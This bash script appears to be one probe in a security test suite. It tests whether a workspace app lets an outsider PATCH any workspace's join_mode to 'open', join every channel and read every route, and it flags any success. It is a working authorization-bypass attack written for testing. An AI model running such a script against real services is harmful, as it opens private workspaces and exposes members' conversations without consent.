#!/usr/bin/env bash
# Attack: open an invite-only workspace by changing its settings, then join it.
#
# PATCH /api/workspaces/{slug} changes name and join_mode and is owner/admin
# only. If the route does not check the caller's role, a stranger sets
# join_mode to "open", joins the channels of what was an invite-only workspace
# and reads them honestly. The outsider tries it on every workspace slug, then
# joins every channel and reads through every route.
# This attack changes state on a vulnerable app, so it runs late (number 30).
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
for s in $(workspace_slugs "$t"); do
  for body in '{"join_mode":"open"}' '{"join_mode":"open","name":"x"}' '{"invite_only":false,"join_mode":"open"}'; do
    api "$t" PATCH "/api/workspaces/$s" "$body"
  done
done | flags
forget
for c in $(channel_ids "$t"); do api "$t" POST "/api/channels/$c/join"; done >/dev/null
forget
sweep_all "$t" | flags
